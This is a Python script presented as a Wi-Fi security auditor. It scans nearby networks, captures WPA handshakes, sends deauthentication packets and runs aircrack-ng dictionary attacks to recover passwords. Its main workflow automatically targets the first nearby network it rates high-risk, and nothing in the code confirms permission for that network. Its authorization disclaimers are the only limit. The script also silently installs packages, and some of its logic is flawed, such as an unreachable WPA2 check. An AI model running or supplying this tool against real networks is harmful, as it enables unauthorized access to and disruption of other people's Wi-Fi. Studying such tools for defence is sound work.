#!/usr/bin/env python3
"""
Wi-Fi Security Auditor & Dictionary Attack Tool
For authorized security testing and educational purposes only.
Unauthorized access to networks is illegal.
"""

import subprocess
import re
import time
import os
import sys
from typing import Dict, List, Optional, Tuple
from dataclasses import dataclass
from enum import Enum
import json

try:
    import pywifi
    from pywifi import const
except ImportError:
    print("⚠️ pywifi not installed. Installing required packages...")
    subprocess.check_call([sys.executable, "-m", "pip", "install", "pywifi"])

try:
    import scapy.all as scapy
except ImportError:
    print("⚠️ scapy not installed. Installing required packages...")
    subprocess.check_call([sys.executable, "-m", "pip", "install", "scapy"])


class SecurityLevel(Enum):
    """Security risk levels for Wi-Fi networks"""
    CRITICAL = "CRITICAL"
    HIGH = "HIGH"
    MEDIUM = "MEDIUM"
    LOW = "LOW"
    MINIMAL = "MINIMAL"


@dataclass
class WiFiNetwork:
    """Represents a detected Wi-Fi network"""
    ssid: str
    bssid: str
    channel: int
    signal_strength: int  # dBm
    encryption: str
    security_level: SecurityLevel
    vulnerabilities: List[str]
    has_clients: bool = False
    wps_enabled: bool = False
    pmkid_available: bool = False


class WiFiAuditor:
    """
    Main class for Wi-Fi security auditing and dictionary attacks.
    Requires root/admin privileges for monitor mode operations.
    """

    def __init__(self, interface: str = "wlan0", passive_mode: bool = False):
        """
        Initialize the Wi-Fi auditor

        Args:
            interface: Wireless interface name (e.g., wlan0)
            passive_mode: If True, don't send deauth packets (stealth mode)
        """
        self.interface = interface
        self.passive_mode = passive_mode
        self.monitor_interface = None
        self.detected_networks: Dict[str, WiFiNetwork] = {}
        self._check_root_privileges()

    def _check_root_privileges(self):
        """Verify root/admin privileges are available"""
        if os.geteuid() != 0:
            print("⚠️ This tool requires root privileges!")
            print("   Run with: sudo python3 wifi_auditor.py")
            sys.exit(1)

    def _get_interface_names(self) -> List[str]:
        """Get list of wireless interface names from iw"""
        try:
            result = subprocess.run(["iw", "dev"], capture_output=True, text=True)
            return re.findall(r'Interface\s+(\S+)', result.stdout)
        except:
            return []

    def setup_monitor_mode(self) -> bool:
        """
        Enable monitor mode on the wireless interface

        Returns:
            bool: True if successful, False otherwise
        """
        print(f"📡 Setting up monitor mode on {self.interface}...")

        try:
            # Stop interfering processes
            subprocess.run(["airmon-ng", "check", "kill"],
                          capture_output=True, text=True)

            # Start monitor mode
            subprocess.run(
                ["airmon-ng", "start", self.interface],
                capture_output=True, text=True
            )

            # Determine actual monitor interface:
            # 1. Look for interface ending with "mon" (airmon-ng may create wlan0mon)
            # 2. Fall back to original name if no mon interface exists
            interfaces = self._get_interface_names()
            mon_interfaces = [i for i in interfaces if i.endswith("mon")]
            if mon_interfaces:
                self.monitor_interface = mon_interfaces[0]
            else:
                self.monitor_interface = self.interface

            print(f"✅ Monitor mode enabled on {self.monitor_interface}")
            return True

        except Exception as e:
            print(f"❌ Failed to enable monitor mode: {e}")
            return False

    def cleanup_monitor_mode(self):
        """Disable monitor mode and clean up"""
        if self.monitor_interface:
            try:
                subprocess.run(
                    ["airmon-ng", "stop", self.monitor_interface],
                    capture_output=True, text=True
                )
                subprocess.run(["systemctl", "restart", "NetworkManager"],
                              capture_output=True, text=True)
                print("✅ Monitor mode disabled")
            except Exception as e:
                print(f"⚠️ Cleanup error: {e}")

    def scan_networks(self, duration: int = 30) -> Dict[str, WiFiNetwork]:
        """
        Scan for nearby Wi-Fi networks using airodump-ng

        Args:
            duration: Scan duration in seconds

        Returns:
            Dict mapping BSSID to WiFiNetwork objects
        """
        print(f"🔍 Scanning for Wi-Fi networks ({duration}s)...")

        if not self.monitor_interface:
            if not self.setup_monitor_mode():
                return {}

        # Clean old output files
        output_file = "/tmp/airodump_output"
        os.system(f"rm -f {output_file}-*.csv 2>/dev/null")

        cmd = [
            "airodump-ng",
            "--output-format", "csv",
            "-w", output_file,
            self.monitor_interface
        ]

        try:
            process = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            time.sleep(duration)
            process.kill()
            process.wait()

            # Parse the CSV output
            networks = self._parse_airodump_csv(f"{output_file}-01.csv")
            self.detected_networks = networks
            return networks

        except Exception as e:
            print(f"❌ Scan failed: {e}")
            return {}
        finally:
            os.system(f"rm -f {output_file}-*.csv 2>/dev/null")

    def _parse_airodump_csv(self, csv_file: str) -> Dict[str, WiFiNetwork]:
        """
        Parse airodump-ng CSV output

        Args:
            csv_file: Path to CSV file

        Returns:
            Dict of detected networks
        """
        networks = {}

        if not os.path.exists(csv_file):
            return networks

        try:
            with open(csv_file, 'r', errors='ignore') as f:
                lines = f.readlines()

            # Parse access points (first section before blank line then station section)
            in_ap_section = False
            for line in lines:
                stripped = line.strip()
                # Detect AP header: contains "BSSID" and "channel" (not station section)
                if "BSSID" in stripped and "channel" in stripped.lower() and "Station" not in stripped:
                    in_ap_section = True
                    continue
                # Stop at station section
                if "Station MAC" in stripped or "BSSID" in stripped and "Power" in stripped:
                    in_ap_section = False
                    continue

                if in_ap_section and stripped:
                    parts = stripped.split(',')
                    if len(parts) >= 14:
                        bssid = parts[0].strip()
                        if bssid and len(bssid) == 17:  # MAC address format
                            ssid = parts[13].strip() if len(parts) > 13 else "[HIDDEN]"

                            # Parse channel
                            channel_str = parts[3].strip()
                            channel = int(channel_str) if channel_str.isdigit() else 0

                            # Parse signal (Power column, index 8)
                            signal_str = parts[8].strip()
                            signal = int(signal_str) if signal_str.lstrip('-').isdigit() else -100

                            # Encryption/Privacy (index 5)
                            encryption = parts[5].strip() if len(parts) > 5 else "UNKNOWN"

                            network = WiFiNetwork(
                                ssid=ssid,
                                bssid=bssid,
                                channel=channel,
                                signal_strength=signal,
                                encryption=encryption,
                                security_level=self._assess_security(encryption),
                                vulnerabilities=[]
                            )

                            networks[bssid] = network

            print(f"✅ Found {len(networks)} networks")

        except Exception as e:
            print(f"⚠️ Error parsing scan results: {e}")

        return networks

    def _assess_security(self, encryption: str) -> SecurityLevel:
        """
        Assess security level based on encryption type

        Args:
            encryption: Encryption string (e.g., WPA2, WPA, WEP, OPEN)

        Returns:
            SecurityLevel enum
        """
        encryption = encryption.upper()

        if "OPEN" in encryption:
            return SecurityLevel.CRITICAL
        if "WEP" in encryption:
            return SecurityLevel.CRITICAL
        if "WPA" in encryption and "WPA3" not in encryption:
            # WPA/WPA2 with TKIP vulnerable to KRACK
            if "TKIP" in encryption:
                return SecurityLevel.HIGH
            return SecurityLevel.MEDIUM
        if "WPA3" in encryption:
            return SecurityLevel.LOW
        if "WPA2" in encryption:
            return SecurityLevel.MEDIUM

        return SecurityLevel.HIGH

    def capture_wpa_handshake(self, bssid: str, channel: int,
                              output_file: str = "/tmp/handshake") -> bool:
        """
        Capture WPA handshake for offline cracking

        Args:
            bssid: Target AP MAC address
            channel: Target channel
            output_file: Output file prefix

        Returns:
            bool: True if handshake captured successfully
        """
        if not self.monitor_interface:
            return False

        print(f"📡 Attempting to capture WPA handshake for {bssid}...")

        # Start capturing on target channel
        cmd = [
            "airodump-ng",
            "--bssid", bssid,
            "--channel", str(channel),
            "-w", output_file,
            self.monitor_interface
        ]

        try:
            process = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)

            # Wait for handshake (60 seconds max)
            max_wait = 60
            handshake_captured = False

            for _ in range(max_wait // 5):
                time.sleep(5)

                # Check if handshake was captured
                try:
                    output = subprocess.check_output(
                        ["aircrack-ng", f"{output_file}-01.cap"],
                        stderr=subprocess.STDOUT,
                        text=True
                    )
                    if "1 handshake" in output:
                        handshake_captured = True
                        break
                except:
                    pass

            process.terminate()

            if handshake_captured:
                print(f"✅ WPA handshake captured! Saved to {output_file}-01.cap")
                return True
            else:
                print("⚠️ No handshake captured. Try again or use deauth attack.")
                return False

        except Exception as e:
            print(f"❌ Handshake capture failed: {e}")
            return False

    def deauth_attack(self, bssid: str, client_mac: str = None, count: int = 5):
        """
        Send deauthentication packets to force client reconnection

        Args:
            bssid: Target AP MAC address
            client_mac: Specific client MAC (optional)
            count: Number of deauth packets
        """
        if self.passive_mode:
            print("⚠️ Passive mode: Deauth attack disabled")
            return

        print(f"🚫 Sending deauth packets to {bssid}...")

        cmd = [
            "aireplay-ng",
            "--deauth", str(count),
            "-a", bssid,
            self.monitor_interface
        ]

        if client_mac:
            cmd.extend(["-c", client_mac])

        try:
            subprocess.run(cmd, capture_output=True, text=True)
            print(f"✅ Deauth packets sent. Handshake capture should occur if clients reconnect.")
        except Exception as e:
            print(f"❌ Deauth attack failed: {e}")

    def crack_password(self, handshake_file: str, wordlist: str) -> Optional[str]:
        """
        Perform dictionary attack on captured handshake

        Args:
            handshake_file: Path to .cap file with handshake
            wordlist: Path to wordlist file

        Returns:
            str: Found password or None
        """
        if not os.path.exists(handshake_file):
            print(f"❌ Handshake file not found: {handshake_file}")
            return None

        if not os.path.exists(wordlist):
            print(f"❌ Wordlist not found: {wordlist}")
            return None

        print(f"🔐 Attempting dictionary attack with {wordlist}...")

        cmd = [
            "aircrack-ng",
            "-w", wordlist,
            "-b", self._extract_bssid(handshake_file),
            handshake_file
        ]

        try:
            result = subprocess.run(cmd, capture_output=True, text=True)

            # Parse output for found key
            if "KEY FOUND" in result.stdout:
                import re
                match = re.search(r'KEY FOUND! \[ (.*) \]', result.stdout)
                if match:
                    password = match.group(1)
                    print(f"✅ Password found: {password}")
                    return password

            print("❌ Password not found in wordlist")
            return None

        except Exception as e:
            print(f"❌ Cracking failed: {e}")
            return None

    def _extract_bssid(self, handshake_file: str) -> str:
        """Extract BSSID from handshake file using aircrack-ng"""
        try:
            result = subprocess.run(
                ["aircrack-ng", handshake_file],
                capture_output=True, text=True
            )
            # Look for BSSID in output
            import re
            match = re.search(r'([0-9A-Fa-f]{2}:[0-9A-Fa-f]{2}:[0-9A-Fa-f]{2}:[0-9A-Fa-f]{2}:[0-9A-Fa-f]{2}:[0-9A-Fa-f]{2})',
                            result.stdout)
            if match:
                return match.group(1)
        except:
            pass
        return ""

    def generate_report(self, output_format: str = "json") -> str:
        """
        Generate security report of scanned networks

        Args:
            output_format: json, csv, or html

        Returns:
            str: Formatted report
        """
        if not self.detected_networks:
            return "No networks detected. Run scan first."

        if output_format == "json":
            report = {
                "scan_time": time.strftime("%Y-%m-%d %H:%M:%S"),
                "total_networks": len(self.detected_networks),
                "networks": []
            }

            for bssid, network in self.detected_networks.items():
                report["networks"].append({
                    "ssid": network.ssid,
                    "bssid": network.bssid,
                    "channel": network.channel,
                    "signal": network.signal_strength,
                    "encryption": network.encryption,
                    "risk_level": network.security_level.value,
                    "wps_enabled": network.wps_enabled
                })

            return json.dumps(report, indent=2)

        elif output_format == "html":
            html = """
            <!DOCTYPE html>
            <html>
            <head>
                <title>Wi-Fi Security Audit Report</title>
                <style>
                    body { font-family: Arial, sans-serif; margin: 20px; background: #f5f5f5; }
                    .network { background: white; border-radius: 8px; padding: 15px; margin-bottom: 10px; box-shadow: 0 2px 4px rgba(0,0,0,0.1); }
                    .critical { border-left: 5px solid #ff4444; }
                    .high { border-left: 5px solid #ff8800; }
                    .medium { border-left: 5px solid #ffcc00; }
                    .low { border-left: 5px solid #44cc44; }
                    .signal { display: inline-block; background: #ddd; padding: 2px 10px; border-radius: 10px; }
                    .ssid { font-weight: bold; font-size: 1.2em; }
                    .bssid { color: #666; font-size: 0.9em; }
                    .risk { float: right; padding: 3px 12px; border-radius: 15px; color: white; }
                    .risk-critical { background: #ff4444; }
                    .risk-high { background: #ff8800; }
                    .risk-medium { background: #ffcc00; color: #333; }
                    .risk-low { background: #44cc44; }
                </style>
            </head>
            <body>
                <h1>🌐 Wi-Fi Security Audit Report</h1>
                <p>Scan Time: """ + time.strftime("%Y-%m-%d %H:%M:%S") + """</p>
                <p>Total Networks: """ + str(len(self.detected_networks)) + """</p>
            """

            for bssid, network in self.detected_networks.items():
                risk_class = network.security_level.value.lower()
                html += f"""
                <div class="network {risk_class}">
                    <span class="ssid">{network.ssid}</span>
                    <span class="bssid">{network.bssid}</span>
                    <span class="risk risk-{risk_class}">{network.security_level.value}</span>
                    <br>
                    <span>Channel: {network.channel}</span> |
                    <span class="signal">Signal: {network.signal_strength} dBm</span> |
                    <span>Encryption: {network.encryption}</span>
                </div>
                """

            html += """
            </body>
            </html>
            """
            return html

        # Default: plain text
        report = f"🌐 Wi-Fi Security Audit\n"
        report += f"=====================\n"
        report += f"Scan Time: {time.strftime('%Y-%m-%d %H:%M:%S')}\n"
        report += f"Total Networks: {len(self.detected_networks)}\n\n"

        for bssid, network in self.detected_networks.items():
            report += f"\n[ {network.security_level.value} ] {network.ssid}\n"
            report += f"  BSSID: {network.bssid}\n"
            report += f"  Channel: {network.channel}\n"
            report += f"  Signal: {network.signal_strength} dBm\n"
            report += f"  Encryption: {network.encryption}\n"
            report += f"  WPS: {'Enabled' if network.wps_enabled else 'Disabled'}\n"

        return report

    def run(self, scan_duration: int = 30, wordlist: str = None):
        """
        Run the complete audit workflow

        Args:
            scan_duration: Duration to scan for networks
            wordlist: Path to wordlist for dictionary attack
        """
        print("\n" + "="*60)
        print("🔒 Wi-Fi Security Auditor")
        print("="*60)
        print("⚠️  For authorized security testing only!")
        print("="*60 + "\n")

        try:
            # Step 1: Scan for networks
            networks = self.scan_networks(duration=scan_duration)

            if not networks:
                print("No networks found. Make sure your adapter supports monitor mode.")
                return

            # Step 2: Display results with risk assessment
            print("\n📊 Results:")
            print("-"*60)

            for bssid, network in networks.items():
                risk_color = {
                    "CRITICAL": "🔴",
                    "HIGH": "🟠",
                    "MEDIUM": "🟡",
                    "LOW": "🟢",
                    "MINIMAL": "🔵"
                }.get(network.security_level.value, "⚪")

                print(f"{risk_color} [{network.security_level.value:>8}] {network.ssid} | {network.encryption} | Signal: {network.signal_strength} dBm")

            print("\n💡 Vulnerable Networks (High Risk):")
            high_risk = [n for n in networks.values()
                        if n.security_level in [SecurityLevel.CRITICAL, SecurityLevel.HIGH]]

            if high_risk:
                for n in high_risk:
                    print(f"  - {n.ssid} ({n.encryption}) - Try dictionary attack?")
            else:
                print("  No high-risk networks found.")

            # Step 3: Dictionary attack on selected network
            if wordlist and high_risk:
                print("\n🔐 Starting dictionary attack on high-risk networks...")
                for network in high_risk[:1]:  # Attack first high-risk network only
                    print(f"\nTarget: {network.ssid}")

                    # Capture handshake
                    if self.capture_wpa_handshake(network.bssid, network.channel):
                        # Crack password
                        password = self.crack_password("/tmp/handshake-01.cap", wordlist)
                        if password:
                            print(f"🎉 Password recovered: {password}")
                        else:
                            print("❌ Password not found in wordlist")

            # Step 4: Generate report
            print("\n📄 Generating report...")
            report = self.generate_report("json")
            print(report)

        except KeyboardInterrupt:
            print("\n🛑 Scan interrupted by user")
        finally:
            self.cleanup_monitor_mode()


def main():
    """CLI entry point"""
    import argparse

    parser = argparse.ArgumentParser(
        description="Wi-Fi Security Auditor - Authorized Testing Only",
        epilog="⚠️ Use only on networks you own or have explicit permission to test."
    )

    parser.add_argument("-i", "--interface", default="wlan0",
                       help="Wireless interface (default: wlan0)")
    parser.add_argument("-d", "--duration", type=int, default=30,
                       help="Scan duration in seconds (default: 30)")
    parser.add_argument("-w", "--wordlist",
                       help="Path to wordlist for dictionary attack")
    parser.add_argument("-p", "--passive", action="store_true",
                       help="Passive mode (no deauth packets)")
    parser.add_argument("-r", "--report-format", choices=["json", "html", "text"],
                       default="json", help="Report format (default: json)")
    parser.add_argument("-o", "--output",
                       help="Output file for report")

    args = parser.parse_args()

    # Create auditor
    auditor = WiFiAuditor(interface=args.interface, passive_mode=args.passive)

    if args.wordlist and not os.path.exists(args.wordlist):
        print(f"❌ Wordlist not found: {args.wordlist}")
        sys.exit(1)

    # Run audit
    auditor.run(scan_duration=args.duration, wordlist=args.wordlist)


if __name__ == "__main__":
    main()
